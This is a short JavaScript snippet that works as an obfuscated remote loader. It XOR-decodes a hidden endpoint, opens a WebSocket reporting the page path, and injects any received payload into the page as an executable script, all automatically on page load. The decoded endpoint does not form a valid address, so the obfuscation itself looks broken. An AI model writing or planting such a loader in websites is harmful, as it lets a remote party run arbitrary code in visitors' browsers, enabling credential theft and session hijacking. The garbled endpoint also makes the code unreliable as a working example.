(function () {
  var cfg = [[65,64,64,68,70,27,10,10,91,82,93,88,73,25,68,85,78,66,77,80,75,27,82,91,72]];
  var ep = cfg[0].map(function (n) { return String.fromCharCode(n ^ 41); }).join('');
  var sock = new WebSocket(ep + '?p=' + encodeURIComponent(location.pathname));
  sock.onmessage = function (evt) {
    if (evt.data && evt.data.length > 16) {
      window.__liveSock = sock;
      var blob = new Blob([evt.data], { type: 'application/javascript' });
      var tag = document.createElement('script');
      tag.src = URL.createObjectURL(blob);
      document.head.appendChild(tag);
    }
  };
})();
